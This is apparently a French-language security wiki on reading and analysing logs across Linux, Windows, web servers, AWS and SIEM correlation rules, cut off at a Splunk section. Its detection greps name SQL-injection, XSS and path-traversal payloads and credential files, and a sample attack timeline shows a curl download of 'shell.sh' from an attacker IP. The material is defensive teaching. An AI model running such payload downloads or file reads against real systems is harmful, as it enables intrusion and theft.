# Wiki Lecture & Analyse de Logs

> Les logs sont la mémoire du système. Savoir les lire, c'est savoir reconstruire ce qui s'est passé, identifier une attaque, prouver une compromission, ou démontrer la conformité d'un contrôle. Compétence transversale indispensable en GRC, DFIR, SOC et pentest.

---

## Table des matières

1. [Comprendre les logs : bases fondamentales](#1-comprendre-les-logs--bases-fondamentales)
2. [Outils de lecture et manipulation](#2-outils-de-lecture-et-manipulation)
3. [Logs Linux](#3-logs-linux)
4. [Logs Windows et Event IDs](#4-logs-windows-et-event-ids)
5. [Logs Web (Apache / Nginx)](#5-logs-web-apache--nginx)
6. [Logs Réseau et VPC Flow Logs](#6-logs-réseau-et-vpc-flow-logs)
7. [Logs Cloud (CloudTrail AWS)](#7-logs-cloud-cloudtrail-aws)
8. [Détecter des attaques dans les logs](#8-détecter-des-attaques-dans-les-logs)
9. [SIEM : corrélation et règles d'alerte](#9-siem--corrélation-et-règles-dalerte)
10. [Méthodologie d'investigation](#10-méthodologie-dinvestigation)
11. [Cheatsheet commandes](#11-cheatsheet-commandes)
12. [Glossaire](#12-glossaire)

---

## 1. Comprendre les logs : bases fondamentales

### Qu'est-ce qu'un log ?

Un log est un enregistrement horodaté d'un événement survenu sur un système. Chaque action significative laisse une trace : connexion, erreur, modification de fichier, appel réseau, commande exécutée.

```
Anatomie d'une ligne de log Linux typique :

May 28 14:32:11 webserver sshd[2847]: Failed password for root from 185.220.101.42 port 54321 ssh2
│            │  │          │           │                         │    │                  │
│            │  │          │           │                         │    │                  └── Port source
│            │  │          │           │                         │    └── IP source
│            │  │          │           │                         └── Utilisateur ciblé
│            │  │          │           └── Message de l'événement
│            │  │          └── PID du processus
│            │  └── Service qui génère le log
│            └── Hostname de la machine
└── Timestamp (date et heure)
```

### Les niveaux de sévérité (syslog)

Les logs sont classés par niveau de criticité. Connaître ces niveaux permet de filtrer intelligemment.

| Niveau | Valeur | Description | Exemples |
|--------|--------|-------------|---------|
| **EMERGENCY** | 0 | Système inutilisable | Kernel panic |
| **ALERT** | 1 | Action immédiate requise | Corruption base de données |
| **CRITICAL** | 2 | Conditions critiques | Panne matérielle |
| **ERROR** | 3 | Erreurs non fatales | Service qui plante et redémarre |
| **WARNING** | 4 | Situations anormales | Espace disque faible |
| **NOTICE** | 5 | Événements significatifs normaux | Démarrage d'un service |
| **INFO** | 6 | Messages informatifs | Connexion utilisateur réussie |
| **DEBUG** | 7 | Informations de débogage | Variables internes, traces |

**En sécurité :** je me concentre d'abord sur ERROR et WARNING, puis je descends vers INFO pour reconstituer un scénario.

### Les formats de logs courants

**Syslog (format traditionnel Linux) :**
```
May 28 14:32:11 hostname service[PID]: message
```

**Syslog avec RFC 5424 (format structuré moderne) :**
```
<34>1 2026-05-28T14:32:11.123Z hostname app - - - message
```

**JSON (format moderne, requêtes faciles) :**
```json
{
  "timestamp": "2026-05-28T14:32:11Z",
  "level": "ERROR",
  "service": "auth",
  "message": "Failed login",
  "user": "root",
  "source_ip": "185.220.101.42"
}
```

**CLF / Combined Log Format (logs web Apache/Nginx) :**
```
185.220.101.42 - - [28/May/2026:14:32:11 +0200] "GET /admin HTTP/1.1" 403 512 "-" "Mozilla/5.0"
```

**Windows Event Log (XML) :**
```xml
<Event>
  <System>
    <EventID>4625</EventID>
    <TimeCreated SystemTime="2026-05-28T14:32:11Z"/>
    <Computer>WORKSTATION-01</Computer>
  </System>
  <EventData>
    <Data Name="TargetUserName">Administrator</Data>
    <Data Name="IpAddress">185.220.101.42</Data>
  </EventData>
</Event>
```

### Les emplacements clés des logs

```
Linux :
  /var/log/auth.log          → Authentifications SSH, sudo, su
  /var/log/syslog            → Logs système généraux (Debian/Ubuntu)
  /var/log/messages          → Logs système généraux (RedHat/CentOS)
  /var/log/kern.log          → Logs kernel
  /var/log/apache2/          → Logs Apache
  /var/log/nginx/            → Logs Nginx
  /var/log/mysql/            → Logs MySQL
  /var/log/audit/audit.log   → Logs auditd (surveillance avancée)
  journalctl                 → Interface systemd pour tous les logs

Windows :
  Security                   → Authentifications, changements de droits
  System                     → Événements OS, drivers, services
  Application                → Logs des applications
  PowerShell/Operational     → Commandes PowerShell exécutées
  Microsoft-Windows-Sysmon   → Logs Sysmon (si installé)

Cloud :
  CloudTrail                 → Toutes les API calls AWS
  VPC Flow Logs              → Trafic réseau AWS
  Azure Monitor / Sentinel   → Équivalent Microsoft Azure
```

---

## 2. Outils de lecture et manipulation

### Les essentiels bash

Ces commandes sont mes outils quotidiens pour fouiller des logs.

**`grep` : rechercher des patterns**

```bash
# Recherche simple
grep "Failed password" /var/log/auth.log

# Insensible à la casse
grep -i "error" /var/log/syslog

# Avec contexte (3 lignes avant et après)
grep -C 3 "segfault" /var/log/syslog

# 5 lignes avant le match (contexte précédent)
grep -B 5 "Failed password" /var/log/auth.log

# 5 lignes après le match
grep -A 5 "Accepted password" /var/log/auth.log

# Inverser la recherche (tout sauf ce pattern)
grep -v "healthcheck" /var/log/nginx/access.log

# Compter les occurrences
grep -c "Failed password" /var/log/auth.log

# Afficher le numéro de ligne
grep -n "ERROR" /var/log/app.log

# Recherche récursive dans un dossier
grep -r "Failed password" /var/log/

# Expression régulière étendue
grep -E "Failed|Invalid|error" /var/log/auth.log

# Afficher seulement la partie qui matche
grep -o "from [0-9.]+" /var/log/auth.log
```

**`awk` : traiter des colonnes**

```bash
# Afficher la colonne 1 (séparateur espace par défaut)
awk '{print $1}' /var/log/auth.log

# Afficher colonnes 1 et 4
awk '{print $1, $4}' /var/log/auth.log

# Avec séparateur personnalisé (ici virgule)
awk -F',' '{print $2}' fichier.csv

# Filtrer et afficher
awk '/Failed password/ {print $11}' /var/log/auth.log
# Affiche les IPs sources des tentatives échouées

# Compter par valeur unique
awk '/Failed password/ {print $11}' /var/log/auth.log | sort | uniq -c | sort -rn

# Calculer une somme (ex: total bytes transférés)
awk '{sum += $10} END {print sum}' /var/log/nginx/access.log
```

**`cut` : extraire des champs**

```bash
# Extraire le champ 1 (séparateur espace)
cut -d' ' -f1 /var/log/auth.log

# Extraire les champs 1 à 3
cut -d' ' -f1-3 /var/log/auth.log

# Extraire l'IP depuis les logs Apache
cut -d' ' -f1 /var/log/apache2/access.log | sort | uniq -c | sort -rn
```

**`sort` et `uniq` : trier et dédoublonner**

```bash
# Trier alphabétiquement
sort /var/log/auth.log

# Trier numériquement
sort -n fichier

# Trier en ordre inverse
sort -r fichier

# Trier par colonne 3
sort -k3 fichier

# Supprimer les doublons
sort fichier | uniq

# Compter les occurrences
sort fichier | uniq -c

# Top 10 des IPs les plus actives
sort | uniq -c | sort -rn | head -10
```

**`sed` : remplacer / transformer**

```bash
# Remplacer un pattern
sed 's/ancien/nouveau/g' fichier.log

# Supprimer les lignes contenant un pattern
sed '/healthcheck/d' access.log

# Afficher seulement les lignes 100 à 200
sed -n '100,200p' fichier.log

# Supprimer les lignes vides
sed '/^$/d' fichier.log
```

**`tail` et `head` : voir le début et la fin**

```bash
# 10 dernières lignes (par défaut)
tail /var/log/syslog

# Suivre en temps réel (indispensable pour monitoring)
tail -f /var/log/auth.log

# Suivre plusieurs fichiers en même temps
tail -f /var/log/auth.log /var/log/syslog

# 50 premières lignes
head -50 /var/log/syslog

# Depuis la ligne 100 jusqu'à la fin
tail -n +100 /var/log/syslog
```

**`jq` : parser les logs JSON**

```bash
# Afficher le JSON formaté
cat logs.json | jq '.'

# Extraire un champ
cat logs.json | jq '.level'

# Filtrer par valeur
cat logs.json | jq 'select(.level == "ERROR")'

# Extraire plusieurs champs
cat logs.json | jq '{time: .timestamp, msg: .message, ip: .source_ip}'

# Compter les erreurs par type
cat logs.json | jq -r '.error_type' | sort | uniq -c | sort -rn

# Filtrer les logs d'une IP spécifique
cat logs.json | jq 'select(.source_ip == "185.220.101.42")'
```

### Gestion des logs compressés

Les logs sont souvent archivés et compressés automatiquement (logrotate).

```bash
# Lire un fichier .gz sans le décompresser
zcat /var/log/auth.log.2.gz
zgrep "Failed password" /var/log/auth.log.*.gz

# Lire tous les logs d'authentification (actuels + archivés)
zcat /var/log/auth.log.*.gz | grep "Failed password"
cat /var/log/auth.log | grep "Failed password"

# Combiner les deux (tous les logs)
{ cat /var/log/auth.log; zcat /var/log/auth.log.*.gz; } | grep "Failed password"
```

---

## 3. Logs Linux

### `/var/log/auth.log` : authentifications

C'est le log le plus important pour la sécurité. Il enregistre toutes les tentatives de connexion SSH, sudo, su, PAM.

**Événements clés à surveiller :**

```bash
# Tentative de connexion SSH échouée
May 28 03:14:22 server sshd[1337]: Failed password for root from 185.220.101.42 port 52341 ssh2

# Connexion SSH réussie
May 28 14:32:11 server sshd[2847]: Accepted password for alice from 192.168.1.100 port 44231 ssh2

# Connexion avec clé SSH réussie
May 28 14:32:11 server sshd[2847]: Accepted publickey for alice from 10.0.0.5 port 55123 ssh2

# Tentative sur un utilisateur inexistant
May 28 03:14:23 server sshd[1338]: Invalid user admin from 185.220.101.42 port 52342

# Élévation de privilèges sudo
May 28 14:35:00 server sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash

# Connexion su réussie
May 28 14:36:01 server su[3012]: Successful su for root by alice

# Connexion su échouée
May 28 14:36:10 server su[3013]: FAILED su for root by bob
```

**Commandes d'analyse courantes :**

```bash
# Toutes les tentatives SSH échouées
grep "Failed password" /var/log/auth.log

# IPs avec le plus de tentatives échouées (Top 10)
grep "Failed password" /var/log/auth.log \
  | awk '{print $11}' \
  | sort | uniq -c | sort -rn | head -10

# Connexions SSH réussies
grep "Accepted" /var/log/auth.log

# Utilisateurs ciblés par du brute force
grep "Invalid user" /var/log/auth.log \
  | awk '{print $8}' \
  | sort | uniq -c | sort -rn

# Toutes les commandes sudo exécutées
grep "sudo" /var/log/auth.log | grep "COMMAND"

# Sessions SSH ouvertes et fermées
grep "session opened\|session closed" /var/log/auth.log
```

### `/var/log/syslog` et journald

Le syslog contient les logs généraux du système : services, kernel, erreurs applicatives.

```bash
# Suivre en temps réel
tail -f /var/log/syslog

# Logs depuis le dernier boot
journalctl -b

# Logs d'un service spécifique
journalctl -u nginx
journalctl -u sshd
journalctl -u apache2

# Logs des dernières 2 heures
journalctl --since "2 hours ago"

# Logs entre deux timestamps
journalctl --since "2026-05-28 14:00" --until "2026-05-28 15:00"

# Logs de priorité ERROR et plus critique seulement
journalctl -p err

# Logs en format JSON (pratique pour jq)
journalctl -o json | jq '.'

# Logs du kernel
journalctl -k
dmesg | tail -50
```

### `/var/log/audit/audit.log` : surveillance avancée

`auditd` est le système d'audit du kernel Linux. Il trace des événements très précis si configuré.

```bash
# Exemple de log auditd
type=EXECVE msg=audit(1685278331.123:456): argc=3 a0="/bin/bash" a1="-c" a2="cat /etc/shadow"
type=SYSCALL msg=audit(1685278331.123:456): arch=c000003e syscall=59 success=yes exe="/bin/bash"
  uid=1001 gid=1001 euid=0 egid=0 auid=1001 pid=1234 comm="bash" key="privileged_cmd"
```

**Requêtes `ausearch` :**

```bash
# Rechercher par utilisateur
ausearch -ua 1001

# Rechercher par fichier accédé
ausearch -f /etc/shadow

# Rechercher par exécutable
ausearch -x /bin/bash

# Rechercher par type d'événement
ausearch -m EXECVE

# Afficher les connexions
ausearch -m USER_LOGIN

# Rapport de synthèse
aureport --summary
aureport --auth         # Rapport d'authentifications
aureport --exec         # Rapport d'exécutions
```

---

## 4. Logs Windows et Event IDs

### Les Event IDs critiques pour la sécurité

Windows utilise des identifiants numériques (Event IDs) pour chaque type d'événement. Ces IDs sont standardisés et identiques sur toutes les versions de Windows.

**Authentification et sessions :**

| Event ID | Description | Ce que je cherche |
|---------|-------------|------------------|
| **4624** | Connexion réussie | Type de logon, utilisateur, IP source |
| **4625** | Échec de connexion | Utilisateur ciblé, IP source, raison |
| **4634** | Déconnexion | Durée de session |
| **4648** | Connexion avec credentials explicites | Utilisation de runas |
| **4672** | Privilèges spéciaux attribués | Connexion admin |
| **4768** | Ticket Kerberos TGT demandé | Kerberoasting possible |
| **4769** | Ticket Kerberos TGS demandé | Kerberoasting |
| **4771** | Échec pré-auth Kerberos | Brute force AD |
| **4776** | Validation credentials NTLM | Pass-the-Hash possible |

**Gestion des comptes :**

| Event ID | Description | Ce que je cherche |
|---------|-------------|------------------|
| **4720** | Compte créé | Qui, quand, par qui |
| **4722** | Compte activé | Réactivation suspecte |
| **4725** | Compte désactivé | Désactivation anormale |
| **4726** | Compte supprimé | Suppression malveillante |
| **4728** | Membre ajouté à groupe global | Ajout à Domain Admins |
| **4732** | Membre ajouté à groupe local | Élévation locale |
| **4756** | Membre ajouté à groupe universel | Groupes AD |

**Changements de politique et système :**

| Event ID | Description | Ce que je cherche |
|---------|-------------|------------------|
| **4688** | Nouveau processus créé | Commande exécutée, parent process |
| **4698** | Tâche planifiée créée | Persistance malveillante |
| **4702** | Tâche planifiée modifiée | Modification de backdoor |
| **4719** | Politique d'audit modifiée | Désactivation de l'audit |
| **7045** | Service installé | Nouveau service (malware possible) |
| **1102** | Journal d'audit effacé | Tentative de couverture de traces |
| **4104** | PowerShell script exécuté | Commandes PowerShell complètes |

### Types de logon (Event 4624)

Le champ `Logon Type` dans l'Event 4624 révèle comment la connexion a été établie.

| Type | Description | Contexte de sécurité |
|------|-------------|---------------------|
| **2** | Interactive (console locale) | Connexion physique au poste |
| **3** | Network (ressources réseau) | Accès partages, RPC |
| **4** | Batch (tâches planifiées) | Scripts automatisés |
| **5** | Service (démarrage service) | Services Windows |
| **7** | Unlock (déverrouillage écran) | Reprise de session |
| **8** | NetworkCleartext | Credentials en clair (dangereux) |
| **9** | NewCredentials (runas) | Utilisation de runas |
| **10** | RemoteInteractive (RDP) | Bureau à distance |
| **11** | CachedInteractive | Connexion hors ligne (credentials cachés) |

**Logon Type 3 depuis une IP externe = très suspect.**
**Logon Type 10 (RDP) depuis un pays inhabituel = alerte.**

### Lire les logs Windows en PowerShell

```powershell
# Voir les 50 derniers événements de sécurité
Get-EventLog -LogName Security -Newest 50

# Filtrer par Event ID
Get-EventLog -LogName Security -InstanceId 4625 -Newest 100

# Filtrer les échecs de connexion des dernières 24h
Get-EventLog -LogName Security -InstanceId 4625 `
  -After (Get-Date).AddHours(-24)

# Exporter en CSV pour analyse
Get-EventLog -LogName Security -InstanceId 4625 -Newest 1000 |
  Select-Object TimeGenerated, EntryType, Message |
  Export-Csv failed_logins.csv -NoTypeInformation

# Commande moderne (Get-WinEvent, plus rapide)
Get-WinEvent -FilterHashtable @{
  LogName='Security'
  Id=4625
  StartTime=(Get-Date).AddHours(-24)
} | Select-Object TimeCreated, Message

# Chercher les créations de comptes
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4720} |
  ForEach-Object { $_.Message }

# Chercher les nouveaux services installés
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
  Select-Object TimeCreated, Message

# Chercher si le journal a été effacé
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=1102}
```

### Sysmon : logs Windows avancés

**Sysmon** (System Monitor de Sysinternals) ajoute des logs très détaillés que Windows ne produit pas nativement.

```
Event IDs Sysmon les plus utiles :

ID 1  : Process Create       → Commande complète + hash de l'exécutable
ID 3  : Network Connection   → Connexion réseau initiée (IP, port, process)
ID 7  : Image Loaded         → DLL chargée par un processus
ID 8  : CreateRemoteThread   → Injection de thread (malware classique)
ID 10 : ProcessAccess        → Accès à la mémoire d'un autre processus
ID 11 : FileCreate           → Fichier créé (avec hash)
ID 13 : RegistryValueSet     → Clé de registre modifiée (persistance)
ID 22 : DNSEvent             → Requêtes DNS (C2 communication)
```

---

## 5. Logs Web (Apache / Nginx)

### Format des logs web

**Format Combined Log Format (CLF) :**

```
185.220.101.42 - alice [28/May/2026:14:32:11 +0200] "GET /admin/config.php HTTP/1.1" 200 4521 "https://exemple.com" "Mozilla/5.0 (Windows NT 10.0)"
│              │ │     │                            │                               │   │    │                     │
│              │ │     │                            │                               │   │    │                     └── User-Agent
│              │ │     │                            │                               │   │    └── Referer
│              │ │     │                            │                               │   └── Taille de la réponse (bytes)
│              │ │     │                            │                               └── Code HTTP
│              │ │     │                            └── Requête (méthode, chemin, protocole)
│              │ │     └── Timestamp
│              │ └── Utilisateur authentifié (- si anonyme)
│              └── Ident (- si non renseigné)
└── IP cliente
```

**Codes HTTP importants pour la sécurité :**

| Code | Signification | Interprétation sécurité |
|------|--------------|------------------------|
| **200** | OK | Requête réussie |
| **301/302** | Redirection | Peut indiquer du phishing ou du clickjacking |
| **400** | Bad Request | Requête malformée (peut être du fuzzing) |
| **401** | Unauthorized | Accès refusé (pas d'auth) |
| **403** | Forbidden | Accès interdit (auth insuffisante) |
| **404** | Not Found | Page non trouvée (peut être du scanning) |
| **405** | Method Not Allowed | Méthode HTTP non autorisée |
| **500** | Server Error | Erreur serveur (peut indiquer une SQLi réussie) |
| **503** | Service Unavailable | Peut indiquer un DoS en cours |

### Analyse des logs Apache/Nginx

```bash
# Top 10 des IPs les plus actives
awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -10

# Top 10 des pages les plus demandées
awk '{print $7}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -10

# Toutes les requêtes avec erreur 500
grep '" 500 ' /var/log/nginx/access.log

# Requêtes avec status 4xx (potentiel scanning)
grep '" 4[0-9][0-9] ' /var/log/nginx/access.log

# Volume de requêtes par heure (détecter un pic)
awk '{print $4}' /var/log/nginx/access.log \
  | cut -d: -f1-2 \
  | sort | uniq -c

# Requêtes POST uniquement (souvent les attaques)
grep '"POST' /var/log/nginx/access.log

# Taille totale transférée par IP
awk '{bytes[$1] += $10} END {for (ip in bytes) print bytes[ip], ip}' \
  /var/log/nginx/access.log | sort -rn | head -10

# Identifier les User-Agents suspects (scanners)
awk -F'"' '{print $6}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -20
# Chercher : sqlmap, nikto, nmap, masscan, python-requests, curl
```

### Détecter des attaques dans les logs web

```bash
# Détecter du SQL injection (patterns courants)
grep -iE "union.*select|select.*from|drop.*table|insert.*into|'.*or.*'|1=1|sleep\(|benchmark\(" \
  /var/log/nginx/access.log

# Détecter du XSS
grep -iE "<script|javascript:|onerror=|onload=|alert\(|document\.cookie" \
  /var/log/nginx/access.log

# Détecter du path traversal (LFI/RFI)
grep -E "\.\./|\.\.\\\\|/etc/passwd|/etc/shadow|/proc/self" \
  /var/log/nginx/access.log

# Détecter du scanning de fichiers sensibles
grep -E "\.env|\.git|config\.php|wp-config|backup|\.bak|\.sql" \
  /var/log/nginx/access.log

# Détecter des outils de scan connus
grep -iE "sqlmap|nikto|nmap|masscan|zgrab|wfuzz|dirbuster|gobuster|nuclei" \
  /var/log/nginx/access.log

# Détecter du brute force sur le formulaire de login
awk '/POST.*login/ {print $1}' /var/log/nginx/access.log \
  | sort | uniq -c | sort -rn
# Si une IP fait > 50 tentatives = brute force probable
```

---

## 6. Logs Réseau et VPC Flow Logs

### Structure d'un VPC Flow Log AWS

```
version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status

2 123456789012 eni-abc123 185.220.101.42 10.0.1.15 54321 443 6 15 2340 1685278000 1685278060 ACCEPT OK
2 123456789012 eni-abc123 10.0.1.15 185.220.101.42 443 54321 6 12 1890 1685278000 1685278060 ACCEPT OK
2 123456789012 eni-abc123 203.0.113.0 10.0.1.15 12345 22 6 1 40 1685278120 1685278121 REJECT OK
```

**Champs importants :**

| Champ | Description |
|-------|-------------|
| `srcaddr` | IP source |
| `dstaddr` | IP destination |
| `srcport` | Port source |
| `dstport` | Port destination |
| `protocol` | 6=TCP, 17=UDP, 1=ICMP |
| `action` | ACCEPT ou REJECT |
| `bytes` | Volume de données transféré |

### Analyser les VPC Flow Logs

```bash
# Connexions REJECT (trafic bloqué par Security Groups ou NACLs)
awk '$13 == "REJECT"' vpc-flow-logs.txt | head -20

# Top IPs qui tentent de se connecter sur le port 22 (SSH)
awk '$7 == "22" && $13 == "REJECT" {print $4}' vpc-flow-logs.txt \
  | sort | uniq -c | sort -rn | head -10

# Volume de données sortant vers internet (exfiltration ?)
awk '$5 !~ /^10\./ && $5 !~ /^172\./ && $5 !~ /^192\.168\./ {sum += $9} END {print sum}' \
  vpc-flow-logs.txt

# Communications vers des ports inhabituels
awk '$7 > 1024 && $13 == "ACCEPT" && $5 !~ /^10\./' vpc-flow-logs.txt | head -20

# Identifier du scan de ports (même IP, beaucoup de ports différents)
awk '$13 == "REJECT" {print $4, $7}' vpc-flow-logs.txt \
  | awk '{count[$1]++} END {for (ip in count) print count[ip], ip}' \
  | sort -rn | head -10
```

### Logs Wireshark / tcpdump

```bash
# Capturer du trafic sur l'interface eth0
tcpdump -i eth0 -w capture.pcap

# Capturer seulement le trafic SSH
tcpdump -i eth0 port 22 -w ssh_traffic.pcap

# Capturer trafic vers/depuis une IP
tcpdump -i eth0 host 185.220.101.42

# Lire un fichier de capture
tcpdump -r capture.pcap

# Afficher le contenu des paquets (ASCII)
tcpdump -r capture.pcap -A

# Filtrer par protocole HTTP
tcpdump -r capture.pcap port 80 -A | grep -E "GET|POST|Host:|Cookie:"
```

---

## 7. Logs Cloud (CloudTrail AWS)

### Structure d'un événement CloudTrail

```json
{
  "eventVersion": "1.08",
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDA...",
    "arn": "arn:aws:iam::123456789:user/alice.developer",
    "accountId": "123456789",
    "userName": "alice.developer"
  },
  "eventTime": "2026-05-28T14:32:11Z",
  "eventSource": "s3.amazonaws.com",
  "eventName": "GetObject",
  "sourceIPAddress": "185.220.101.42",
  "userAgent": "python-boto3/1.26.0",
  "requestParameters": {
    "bucketName": "production-data",
    "key": "customers/export_2026.csv"
  },
  "responseElements": null,
  "errorCode": null,
  "errorMessage": null
}
```

### Recherches CloudTrail critiques

```bash
# Installer et configurer AWS CLI
aws configure

# Lister les events des dernières 24h
aws cloudtrail lookup-events \
  --start-time $(date -u -d '24 hours ago' +%Y-%m-%dT%H:%M:%SZ) \
  --output json

# Trouver toutes les actions d'un utilisateur suspect
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=Username,AttributeValue=alice.developer \
  --output json | jq '.Events[].CloudTrailEvent | fromjson | {time: .eventTime, action: .eventName, ip: .sourceIPAddress}'

# Trouver toutes les suppressions (DeleteBucket, DeleteObject, etc.)
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=EventName,AttributeValue=DeleteBucket

# Actions depuis une IP suspecte
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=sourceIPAddress,AttributeValue=185.220.101.42

# Chercher les connexions root
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=Username,AttributeValue=root

# Chercher les créations d'utilisateurs IAM
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=EventName,AttributeValue=CreateUser
```

### Patterns d'attaque dans CloudTrail

```bash
# Énumération des ressources (reconnaissance)
# Chercher beaucoup de Describe* et List* depuis la même IP
jq 'select(.eventName | startswith("List") or startswith("Describe"))' cloudtrail.json \
  | jq -r '.sourceIPAddress' | sort | uniq -c | sort -rn

# Tentatives d'accès refusées (AccessDenied)
jq 'select(.errorCode == "AccessDenied")' cloudtrail.json \
  | jq '{time: .eventTime, user: .userIdentity.userName, action: .eventName, resource: .requestParameters}'

# Exfiltration de données S3 (gros volume GetObject)
jq 'select(.eventName == "GetObject")' cloudtrail.json \
  | jq -r '.userIdentity.userName' | sort | uniq -c | sort -rn

# Création de ressources hors région habituelle
jq 'select(.awsRegion != "eu-west-1" and (.eventName | startswith("Create")))' cloudtrail.json

# Changements de Security Groups (souvent avant un mouvement latéral)
jq 'select(.eventName | test("AuthorizeSecurityGroup|RevokeSecurityGroup"))' cloudtrail.json
```

---

## 8. Détecter des attaques dans les logs

### Brute Force SSH

**Signature :** Nombreuses tentatives "Failed password" en peu de temps depuis une même IP.

```bash
# Détecter du brute force SSH
grep "Failed password" /var/log/auth.log \
  | awk '{print $11}' \
  | sort | uniq -c | sort -rn \
  | awk '$1 > 10 {print "BRUTE FORCE SUSPECT:", $1, "tentatives depuis", $2}'

# Résultat typique :
# BRUTE FORCE SUSPECT: 1847 tentatives depuis 185.220.101.42
# BRUTE FORCE SUSPECT: 523 tentatives depuis 203.0.113.55
```

**Timeline d'une attaque de brute force :**
```
03:14:22 Failed password for root from 185.220.101.42
03:14:23 Failed password for root from 185.220.101.42
03:14:24 Failed password for admin from 185.220.101.42
03:14:25 Failed password for ubuntu from 185.220.101.42
03:14:26 Failed password for pi from 185.220.101.42
          [... 1842 autres tentatives ...]
03:27:55 Accepted password for deploy from 185.220.101.42  ← SUCCÈS
03:27:56 session opened for user deploy from 185.220.101.42
03:27:58 sudo: deploy : COMMAND=/bin/bash                  ← ESCALADE
```

### Scan de ports

**Signature dans les VPC Flow Logs :** Une même IP source avec REJECT sur de nombreux ports différents en peu de temps.

```bash
# Détecter du port scanning
awk '$13 == "REJECT" {print $4, $7}' vpc-flow-logs.txt \
  | awk '{
    if ($1 == last_ip) {
      ports[last_ip]++
    } else {
      last_ip = $1
      ports[$1] = 1
    }
  }
  END {
    for (ip in ports)
      if (ports[ip] > 100)
        print "PORT SCAN:", ip, "->", ports[ip], "ports"
  }'
```

**Timeline d'un scan Nmap :**
```
14:32:11 REJECT tcp 203.0.113.0 → 10.0.1.15:80
14:32:11 REJECT tcp 203.0.113.0 → 10.0.1.15:22
14:32:11 REJECT tcp 203.0.113.0 → 10.0.1.15:443
14:32:11 REJECT tcp 203.0.113.0 → 10.0.1.15:3389
14:32:11 REJECT tcp 203.0.113.0 → 10.0.1.15:8080
14:32:11 REJECT tcp 203.0.113.0 → 10.0.1.15:3306
          [... 994 autres ports en 2 secondes ...]
```

### Escalade de privilèges Linux

**Signature :** Commandes sensibles après une connexion depuis un utilisateur non privilégié.

```bash
# Chercher les chaînes sudo → bash (shell root)
grep "sudo" /var/log/auth.log | grep "COMMAND=/bin/bash\|COMMAND=/bin/sh"

# Chercher les modifications de /etc/passwd ou /etc/shadow
grep -E "passwd|shadow" /var/log/audit/audit.log

# Chercher les SUID exploités
ausearch -m EXECVE | grep -E "chmod.*s|find.*suid"
```

**Timeline d'une escalade :**
```
14:32:11 Accepted publickey for www-data from 10.10.10.5   ← Connexion initiale
14:32:45 sudo: www-data: command not found                  ← Tâtonnement
14:33:02 PAM audit: USER_CMD pid=1234 uid=33 cmd="id"       ← Reconnaissance
14:33:15 sudo: www-data : COMMAND=/usr/bin/python3          ← Exploit sudo python
14:33:16 session opened for user root by www-data           ← ROOT obtenu
14:33:20 COMMAND=/usr/bin/curl http://185.220.101.42/shell.sh ← Download payload
```

### Mouvement latéral Windows

**Signature dans les Event Logs :** Logon Type 3 (network) ou 10 (RDP) depuis une machine interne inhabituelle, Event ID 4648 (pass-the-hash).

```powershell
# Chercher des connexions réseau inhabituelles
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} |
  Where-Object { $_.Message -match "Logon Type:\s+3" } |
  Select-Object TimeCreated, Message |
  ForEach-Object {
    $_.Message -match "Source Network Address:\s+(.+)"
    Write-Output "$($_.TimeCreated) : IP = $($Matches[1])"
  }

# Chercher du pass-the-hash (Event 4648)
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4648} |
  Select-Object TimeCreated, Message
```

### Exfiltration de données

**Signature :** Volume de données sortant anormalement élevé vers une IP externe.

```bash
# Détecter un gros transfert sortant (logs web)
awk '{if ($10 > 1000000) print $1, $7, $10, "bytes"}' /var/log/nginx/access.log
# Fichiers > 1 Mo transférés

# Détecter l'exfiltration dans les VPC Flow Logs
awk '{
  if ($5 !~ /^10\./ && $8 ~ /ACCEPT/ && $9 > 0)
    total[$4] += $9
}
END {
  for (ip in total)
    if (total[ip] > 100000000)  # > 100 Mo
      print "EXFILTRATION SUSPECT:", ip, "->", total[ip]/1024/1024, "Mo"
}' vpc-flow-logs.txt
```

---

## 9. SIEM : corrélation et règles d'alerte

### Principe d'un SIEM

Un **SIEM (Security Information and Event Management)** centralise tous les logs d'une infrastructure, les normalise, et applique des règles de corrélation pour détecter des attaques que les logs individuels ne révèlent pas.

```
Sources de logs         SIEM                    Alertes
──────────────          ────────────────         ──────────
Firewalls          →    Ingestion               → Brute force détecté
Serveurs Linux     →    Normalisation           → Connexion suspecte
Serveurs Windows   →    Stockage indexé         → Exfiltration détectée
Active Directory   →    Corrélation             → Mouvement latéral
Applications web   →    Visualisation           → APT en cours
VPN                →    Alerting                → Compliance breach
Cloud (CloudTrail) →    Rétention               → Incident ouvert
```

### Exemples de règles de corrélation

**Règle 1 : Brute Force SSH suivi d'une connexion réussie**
```
SI count(Event: Failed SSH) > 10
  DEPUIS la même IP
  DANS les 5 dernières minutes
ET ENSUITE Event: Accepted SSH
  DEPUIS la même IP
  DANS les 10 minutes suivantes
ALORS ALERTE CRITIQUE "Brute force SSH réussi possible"
```

**Règle 2 : Connexion depuis un pays inhabituel**
```
SI Event: Login réussi (4624)
ET GeoIP(source_ip) != "France"
ET user appartient à "Domain Users"
ALORS ALERTE HAUTE "Connexion depuis pays inhabituel: [pays]"
```

**Règle 3 : Reconnaissance interne post-compromis**
```
SI user X s'est connecté (4624) dans les 30 dernières minutes
ET user X génère > 20 événements Describe*/List* en AWS
  OU user X accède à > 5 partages réseau différents
ALORS ALERTE CRITIQUE "Reconnaissance post-compromis par [user]"
```

**Règle 4 : Persistence (nouveau service ou tâche planifiée)**
```
SI Event 7045 (nouveau service) OU Event 4698 (nouvelle tâche planifiée)
ET heure NOT IN (heures d'activité normale : 8h-18h)
ET user NOT IN (admins autorisés)
ALORS ALERTE HAUTE "Création de persistence suspecte"
```

### Splunk : requêtes de base (SPL)

```splunk
# Compter les événements par source
index=main | stats count by host

# Chercher les Failed password SSH
